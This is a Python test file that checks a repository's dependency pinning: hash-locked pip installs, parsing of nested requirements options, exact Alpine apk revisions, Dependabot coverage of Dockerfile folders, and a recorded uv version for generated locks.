    workflow(root, "pip install --require-hashes -r scripts/requirements.txt",
             "pip install --require-hashes -r scripts/hashed.txt",
             "pip install --require-hashes -r scripts/not-there.txt")
    assert problems(root) == [
        (".github/workflows/ci.yml", 8, "reads scripts/requirements.txt, whose line 5 (zizmor==1.17.0) has no --hash=sha256:"),
        (".github/workflows/ci.yml", 12, "reads scripts/not-there.txt, which git does not track, so nothing can check its hashes")]


# Each spelling pip 26.3's option parser reads as another requirements file, a constraints file or an editable install
# on an option line of a requirements file: short, joined, long with a space or =, and a long name cut short.
NESTED_LINES = ("--require-hashes -r more.txt", "--require-hashes -rmore.txt", "--require-hashes --requirement more.txt",
                "--require-hashes --requirement=more.txt", "--require-hashes --requirem=more.txt",
                "--no-binary :all: -c constraints.txt", "--require-hashes --constraint=constraints.txt",
                "--pre --cons constraints.txt", "--require-hashes -e ./src", "--require-hashes --editable=./src",
                "--require-hashes --edit ./src", "--index-url https://example.com/simple --requirement=more.txt")


@pytest.mark.parametrize("line", NESTED_LINES)
def test_a_requirements_file_with_an_option_line_that_reads_another_file_or_an_editable_install_is_not_a_pin(
        tmp_path, line):
    # The reader passed over every option line but one that
    # starts with -e, so --require-hashes -r more.txt passed while pip installs what more.txt pins. Failed before its
    # fix: no problem.
    root = gitrepo.init(tmp_path / "repo")
    requirements(root, "scripts/requirements.txt", HASHED + f"{line}\n")
    requirements(root, "scripts/more.txt", "zizmor==1.17.0\n")
    workflow(root, "pip install --require-hashes -r scripts/requirements.txt")
    assert problems(root) == [
        (".github/workflows/ci.yml", 8, f"reads scripts/requirements.txt, whose line 3 ({line}) reads another"
                                        " requirements file, a constraints file or an editable install, so nothing can"
                                        " check its hashes")]


def test_a_comment_line_ends_a_continuation_in_a_requirements_file_as_pip_reads_it(tmp_path):
    # pip ends a continued line at a comment line, even one that
    # ends in a backslash, so it installs the requirement after it. The reader joined that requirement to the comment
    # and dropped it, so its missing hash went unseen. Failed before its fix: no problem.
    root = gitrepo.init(tmp_path / "repo")
    requirements(root, "scripts/requirements.txt",
                 "pyyaml==6.0.3 \\\n    --hash=sha256:" + "a" * 64 + " \\\n# pinned by hand, see below \\\nzizmor==1.17.0\n")
    workflow(root, "pip install --require-hashes -r scripts/requirements.txt")
    assert problems(root) == [
        (".github/workflows/ci.yml", 8, "reads scripts/requirements.txt, whose line 4 (zizmor==1.17.0) has no --hash=sha256:")]


def test_no_dependabot_entry_rebases_its_pull_request_by_itself():
    # Failed before: no entry said it, so each merge to main started the CI run of every open update again.
    entries = yaml.safe_load((REPO / ".github" / "dependabot.yml").read_text())["updates"]
    assert entries and [e for e in entries if e.get("rebase-strategy") != "disabled"] == []


def test_every_pip_install_in_the_real_repository_is_hashed():
    installs = pins.pip_installs(REPO)
    assert [(i.file, i.problem) for i in installs if i.problem] == []
    # ci.yml's policy, lab, lab-2, lab-3, lab-4, lab-5, lab-6, lab-7, lab-8 and lab-9 jobs, the Semgrep environment, repo-checks and workflow-audit, and in each of the
    # six unit test shards the dev requirements and a Semgrep environment; the freshness workflow's two (its scripts and,
    # for the verified fetch a locked folder is staged through, Knight's own); the image architecture workflow's
    # scripts; the workflow guard's; the browser; the crawler; the dev requirements in each of the milestone Windows workflow's
    # two jobs, x64 and arm64; garak's two, its build backend and then its requirements; Snyk
    # Agent Scan's one; PyRIT's two, its build backend and then its requirements;
    # re-identify's one, LIEF alone; the recording relay's one, h11 alone; the disguised crawl's one, its hashed
    # wheels; and jwt_tool's two, offline
    # from the files its lock pins, its build backend and then its requirements.
    assert sorted({i.file for i in installs}) == [".github/workflows/ci.yml", ".github/workflows/image-arch.yml",
                                                  ".github/workflows/milestone-macos.yml",
                                                  ".github/workflows/milestone-windows.yml",
                                                  ".github/workflows/tool-freshness.yml",
                                                  ".github/workflows/workflow-guard.yml", "containers/agent-scan/Dockerfile",
                                                  "containers/browser-signin/Dockerfile", "containers/browser/Dockerfile", "containers/crawler/Dockerfile", "containers/garak/Dockerfile",
                                                  "containers/jwt_tool/Dockerfile", "containers/pyrit/Dockerfile", "containers/re-identify/Dockerfile", "containers/stealth/Dockerfile", "lab/grpc/Dockerfile", "sandbox/proxy/Dockerfile"]
    # Twenty-seven: the fourth unit shard brought two, and PyRIT two. Thirty since
    # the fourth lab job, lab-4, brought one, thirty-one with the browser's one,
    # and thirty-two since the fifth lab job, lab-5, brought one,
    # thirty-three with the recording relay's one, thirty-four with the disguised crawl's one,
    # thirty-five with the signed-in browser's one, the browser's own over again, thirty-six with the sixth lab job's one,
    # thirty-eight with the milestone macOS workflow's two, the dev requirements and the Semgrep environment;
    # thirty-nine with re-identify's one, LIEF alone, and forty-one with the freshness workflow's arm64 check, whose two are the
    # check job's; forty-three with jwt_tool's image's two, and forty-four with the seventh lab job's one, and forty-five with the one of the practice lab's gRPC server,
    # and forty-six with the eighth lab job's one; forty-eight with the sixth unit shard's two,
    # and forty-nine with the ninth lab job's one.
    assert len(installs) == 49


def apk(root, rel, text):
    (root / rel).parent.mkdir(parents=True, exist_ok=True)
    (root / rel).write_text(text)
    gitrepo.stage(root, rel)


def test_an_apk_add_with_an_exact_revision_is_a_pin(tmp_path):
    # Failed before its fix: pins.py read no apk add, so an Alpine revision the index had dropped was never reported.
    root = gitrepo.init(tmp_path / "repo")
    apk(root, "tool/Dockerfile",
        f"ARG GO=golang:1.26.9-alpine3.24@{D1}\n"
        "FROM ${GO} AS build\n"
        "RUN apk add --no-cache --virtual .deps build-base=0.5-r4 \\\n"
        "      libpcap-dev=1.10.7-r0 && make\n"
        "FROM build AS more\n"
        "RUN apk add --no-cache zlib-dev=1.4-r0\n"
        f"FROM alpine:3.24.2@{D2}\n"
        'RUN ["apk", "add", "--no-cache", "--upgrade", "libstdc++=15.2.0-r5", "curl", "zlib>=1.3"]\n'
        'RUN ["apk", "del", "--purge", "busybox"]\n'
        f"FROM debian:13@{D3}\n"
        "RUN apk add musl=1.2.5-r0\n"
        f"FROM alpine:3.24.2@{D2}\n"
        "RUN apk add fuzzy=~1.2-r0 edgy@testing=1.0-r0\n")
    got = [(p.file, p.line, p.package, p.revision, p.branch, p.problem) for p in pins.apk_pins(root)]
    loose = "not pinned to an exact revision, so apk takes whatever the index serves"
    assert got == [
        ("tool/Dockerfile", 3, "build-base", "0.5-r4", "v3.24", ""),
        ("tool/Dockerfile", 3, "libpcap-dev", "1.10.7-r0", "v3.24", ""),
        # A stage built from an earlier stage keeps that stage's Alpine branch.
        ("tool/Dockerfile", 6, "zlib-dev", "1.4-r0", "v3.24", ""),
        ("tool/Dockerfile", 8, "libstdc++", "15.2.0-r5", "v3.24", ""),
        ("tool/Dockerfile", 8, "curl", "", "v3.24", loose),
        ("tool/Dockerfile", 8, "zlib", "", "v3.24", loose),
        ("tool/Dockerfile", 11, "musl", "1.2.5-r0", "",
         "installed on a base image whose tag names no Alpine release, so nothing can say which index serves it"),
        # =~ read as = with version ~1.2-r0, an exact pin no index holds, and a tagged
        # repository's package was looked up in main and community; each would read stale forever.
        ("tool/Dockerfile", 13, "fuzzy", "", "v3.24", loose),
        ("tool/Dockerfile", 13, "edgy", "1.0-r0", "v3.24", pins.APK_TAGGED)]


def test_every_apk_add_in_the_real_repository_pins_an_exact_revision():
    found = pins.apk_pins(REPO)
    assert [(p.file, p.package, p.problem) for p in found if p.problem] == []
    assert {p.branch for p in found} == {"v3.24"}
    assert {(p.file, p.line) for p in found} >= {("containers/nmap/Dockerfile", 22), ("sandbox/guard/Dockerfile", 11)}
    assert ("sandbox/guard/Dockerfile", 11, "iptables", "1.8.13-r0") in {(p.file, p.line, p.package, p.revision) for p in found}


def dependabot(root, *dirs):
    (root / ".github").mkdir(parents=True, exist_ok=True)
    lines = ["version: 2", "updates:", "  - package-ecosystem: docker", "    directories:"]
    lines += [f"      - {d}" for d in dirs]
    (root / ".github" / "dependabot.yml").write_text("\n".join(lines) + "\n")
    gitrepo.stage(root, ".github/dependabot.yml")


def test_a_build_folder_missing_from_dependabot_is_reported(tmp_path):
    gitrepo.init(tmp_path)
    for folder in ("a", "b/c", "tests/fixtures/d"):
        (tmp_path / folder).mkdir(parents=True)
        (tmp_path / folder / "Dockerfile").write_text(f"FROM example/x:1@{D1}\n")
        gitrepo.stage(tmp_path, f"{folder}/Dockerfile")
    dependabot(tmp_path, "/a")
    assert pins.dependabot_gaps(tmp_path) == [
        "b/c/Dockerfile: the folder /b/c is not under the docker entry's directories in .github/dependabot.yml, "
        "so Dependabot never proposes a bump of its base image"]
    dependabot(tmp_path, "/a", "/b/c")
    assert pins.dependabot_gaps(tmp_path) == []


def test_a_missing_dependabot_file_is_reported(tmp_path):
    gitrepo.init(tmp_path)
    (tmp_path / "a").mkdir()
    (tmp_path / "a" / "Dockerfile").write_text(f"FROM example/x:1@{D1}\n")
    gitrepo.stage(tmp_path, "a/Dockerfile")
    assert pins.dependabot_gaps(tmp_path) == [".github/dependabot.yml: missing, so no build folder gets base image bumps"]


def test_a_gitignored_build_copy_is_neither_a_build_folder_nor_a_dependabot_gap(tmp_path):
    # Failed before its fix: pip install . copies sandbox/guard/ into build/lib/knight/_resources (setup.py), which .gitignore
    # keeps out of the repository, and the walk on disk read the copy as a build folder Dependabot does not watch.
    root = gitrepo.init(tmp_path / "repo")
    (root / ".gitignore").write_text("build/\n")
    for folder in ("sandbox/guard", "build/lib/knight/_resources/sandbox/guard"):
        (root / folder).mkdir(parents=True)
        (root / folder / "Dockerfile").write_text(f"FROM example/x:1@{D1}\n")
    gitrepo.stage(root, ".gitignore", "sandbox/guard/Dockerfile")
    dependabot(root, "/sandbox/guard")
    assert pins.build_files(root) == [("sandbox/guard", "sandbox/guard/Dockerfile")]
    assert pins.dependabot_gaps(root) == []


def test_the_real_repository_lists_every_build_folder_for_dependabot():
    assert pins.dependabot_gaps(REPO) == []


def test_check_repo_fails_on_a_build_folder_dependabot_does_not_know(tmp_path, monkeypatch):
    check_repo = load("check_repo")
    root = gitrepo.init(tmp_path / "repo")
    (root / "newtool").mkdir(parents=True)
    (root / "newtool" / "Dockerfile").write_text(f"FROM example/x:1@{D1}\n")
    gitrepo.stage(root, "newtool/Dockerfile")
    dependabot(root, "/other")
    monkeypatch.setattr(check_repo, "ROOT", root)
    errors = []
    check_repo.check_pins(errors)
    assert len(errors) == 1 and errors[0].startswith("newtool/Dockerfile: the folder /newtool is not under")


# A lock uv wrote is reproducible only against the uv that wrote it, so pins.py records one uv version (UV_VERSION)
# and check_repo.check_uv_version holds every lock whose header names a uv command to it. The two header forms uv
# writes.
UV_LOCK_AUTOGENERATED = (
    "# This file was autogenerated by uv via the following command:\n"
    "#    uv pip compile requirements.in --generate-hashes -o requirements.txt\n"
    "anyio==4.15.1\n"
)
UV_LOCK_COMPILED_BY = (
    "# Compiled by uv for x86_64 with the command below, from requirements.in.\n"
    "#    uv pip compile --python-platform x86_64-manylinux_2_28 requirements.in -o requirements.txt\n"
    "torch==2.15.0\n"
)


def test_uv_locks_finds_a_lock_in_either_header_form_and_leaves_the_rest(tmp_path):
    root = gitrepo.init(tmp_path / "repo")
    (root / "requirements.txt").write_text(UV_LOCK_AUTOGENERATED)
    (root / "sub").mkdir()
    (root / "sub" / "requirements.txt").write_text(UV_LOCK_COMPILED_BY)
    # a requirements file no uv wrote, the .in it compiles from, and a file that is not a requirements lock: none is one
    (root / "requirements-plain.txt").write_text("# hand written\nanyio==4.15.1\n")
    (root / "requirements.in").write_text("anyio\n")
    (root / "notes.txt").write_text("#    uv pip compile here but not a lock\n")
    gitrepo.stage(root, ".")
    locks = pins.uv_locks(root)
    assert {(f, line) for f, line, _ in locks} == {("requirements.txt", 2), ("sub/requirements.txt", 2)}
    commands = {f: c for f, _, c in locks}
    assert commands["requirements.txt"] == "uv pip compile requirements.in --generate-hashes -o requirements.txt"
    assert commands["sub/requirements.txt"].startswith("uv pip compile --python-platform x86_64-manylinux_2_28")


def test_a_fixture_lock_under_tests_is_not_a_uv_lock(tmp_path):
    # Files under the skipped folders are left out (pins._files), so a fixture lock is never held to a uv version.
    root = gitrepo.init(tmp_path / "repo")
    (root / "tests" / "fixtures").mkdir(parents=True)
    (root / "tests" / "fixtures" / "requirements.txt").write_text(UV_LOCK_AUTOGENERATED)
    gitrepo.stage(root, ".")
    assert pins.uv_locks(root) == []


def _uv_tree(tmp_path, monkeypatch, uv_version, files):
    check_repo = load("check_repo")
    root = gitrepo.init(tmp_path / "repo")
    for name, text in files.items():
        (root / name).parent.mkdir(parents=True, exist_ok=True)
        (root / name).write_text(text)
    gitrepo.stage(root, ".")
    monkeypatch.setattr(check_repo, "ROOT", root)
    monkeypatch.setattr(check_repo.pins, "UV_VERSION", uv_version)
    return check_repo


def test_check_uv_version_flags_every_uv_lock_when_no_uv_version_is_recorded(tmp_path, monkeypatch):
    # Two locks, so a regression that reported only the first would be caught.
    check_repo = _uv_tree(tmp_path, monkeypatch, "",
                          {"requirements.txt": UV_LOCK_AUTOGENERATED, "sub/requirements.txt": UV_LOCK_COMPILED_BY})
    errors: list[str] = []
    check_repo.check_uv_version(errors)
    assert errors == [
        "requirements.txt:2: the lock header names a uv command but the repository records no uv version "
        "(scripts/pins.py UV_VERSION): uv pip compile requirements.in --generate-hashes -o requirements.txt",
        "sub/requirements.txt:2: the lock header names a uv command but the repository records no uv version "
        "(scripts/pins.py UV_VERSION): uv pip compile --python-platform x86_64-manylinux_2_28 requirements.in -o requirements.txt",
    ]


def test_check_uv_version_treats_a_missing_uv_version_constant_as_unrecorded(tmp_path, monkeypatch):
    # Deleting UV_VERSION from pins.py must read as "no version recorded", not crash the whole check (getattr default).
    check_repo = _uv_tree(tmp_path, monkeypatch, "", {"requirements.txt": UV_LOCK_AUTOGENERATED})
    monkeypatch.delattr(check_repo.pins, "UV_VERSION")
    errors: list[str] = []
    check_repo.check_uv_version(errors)
    assert len(errors) == 1 and errors[0].startswith("requirements.txt:2: the lock header names a uv command")


def test_uv_locks_reads_only_the_header_not_a_body_comment(tmp_path):
    # A `# uv ...` comment below the first requirement is not the header uv writes its command in, so it is not a lock.
    root = gitrepo.init(tmp_path / "repo")
    (root / "requirements.txt").write_text("# hand written, no uv header\nanyio==4.15.1\n# uv pip install something\n")
    gitrepo.stage(root, ".")
    assert pins.uv_locks(root) == []


def test_check_uv_version_passes_once_a_uv_version_is_recorded(tmp_path, monkeypatch):
    check_repo = _uv_tree(tmp_path, monkeypatch, "0.13.6", {"requirements.txt": UV_LOCK_AUTOGENERATED})
    errors: list[str] = []
    check_repo.check_uv_version(errors)
    assert errors == []


def test_check_uv_version_ignores_a_lock_no_uv_wrote(tmp_path, monkeypatch):
    check_repo = _uv_tree(tmp_path, monkeypatch, "", {"requirements.txt": "# hand written\nanyio==4.15.1\n"})
    errors: list[str] = []
    check_repo.check_uv_version(errors)
    assert errors == []


def test_the_real_repository_records_a_uv_version_for_its_uv_locks():
    check_repo = load("check_repo")
    # The exact set, so losing a lock to a regex regression (the crawler lock alone would keep a non-empty list) fails.
    assert {f for f, _, _ in pins.uv_locks(REPO)} == {
        "containers/agent-scan/requirements.txt",
        "containers/browser-signin/requirements.txt",
        "containers/browser/requirements.txt",
        "containers/crawler/requirements.txt",
        "containers/garak/requirements.txt",
        "containers/pyrit/requirements.txt",
        "requirements-dev.txt",
        "scripts/requirements-semgrep.txt",
        "containers/stealth/requirements.txt",
    }
    errors: list[str] = []
    check_repo.check_uv_version(errors)
    assert errors == []


def test_the_uv_version_fact_reads_the_pins_constant():
    # The record is one place: the uv_version fact resolves to scripts/pins.py UV_VERSION. If the fact is removed or
    # repointed, this fails, so the marked-copy guard of condition B keeps holding the doc copies to the real record.
    facts = load("facts")
    errors: list[str] = []
    loaded = facts.load(errors)
    assert errors == []
    assert loaded["uv_version"]["value"] == pins.UV_VERSION


def test_the_uv_version_fact_flags_an_unmarked_prose_copy():
    # An untagged pattern forces any "uv <version>" written in prose to carry the marker, so a second unmarked copy
    # cannot drift from the record (condition B).
    fact = yaml.safe_load((REPO / "config/facts.yaml").read_text(encoding="utf-8"))["facts"]["uv_version"]
    sample = f"Compile with uv {pins.UV_VERSION} to regenerate the lock."
    captured = [m.group(1) for pattern in (fact.get("untagged") or []) for m in [re.search(pattern, sample)] if m]
    assert pins.UV_VERSION in captured, "uv_version needs an untagged pattern that flags an unmarked 'uv <version>' prose copy"
